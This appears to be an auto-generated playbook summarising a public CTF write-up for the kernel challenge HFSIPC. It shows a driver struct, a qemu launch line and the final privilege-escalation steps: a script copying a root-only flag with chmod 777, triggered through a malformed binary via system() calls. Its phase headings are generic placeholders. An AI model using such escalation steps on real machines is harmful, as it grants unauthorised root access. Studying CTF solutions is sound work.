# HFSIPC

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8EB3584D75CD5CB9`
> Repository: perfectblue/ctf-writeups
> Original path: 2019/midnightsun-ctf-2019-quals/HFSIPC/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/midnightsun-ctf-2019-quals/HFSIPC/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2019
**Difficulty:** 

## Description

Public 2019 write-up for HFSIPC.

## Concept

Reproduce the documented solution for HFSIPC and recover the flag.

## Objective

Reproduce the documented solution for HFSIPC and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
struct channel_info {
	long id; // identify channels
	long data; // pointer to malloced data
	long malloc_size; // size of malloced data
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
qemu-system-x86_64 \
    -m 128M \
    -cpu max,+smap,+smep,check \
    -kernel ./bzImage \
    -initrd rootfs.img.gz \
    -append 'root=/dev/ram rw console=ttyS0 rdinit=/sbin/init loglevel=3 oops=panic panic=1' \
    -no-reboot \
    -nographic \
    -monitor /dev/null

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** #!/bin/sh
/bin/cp /root/flag /home/user/flag
/bin/chmod 777 /home/user/flag

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
system("echo -ne '#!/bin/sh\n/bin/cp /root/flag /home/user/flag\n/bin/chmod 777 /home/user/flag' > /home/user/sice.sh");
system("chmod +x /home/user/sice.sh");
system("echo -ne '\\xff\\xff\\xff\\xff' > /home/user/ll");
system("chmod +x /home/user/ll");
system("/home/user/ll");
system("cat /home/user/flag");
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2019/midnightsun-ctf-2019-quals/HFSIPC/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/midnightsun-ctf-2019-quals/HFSIPC/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
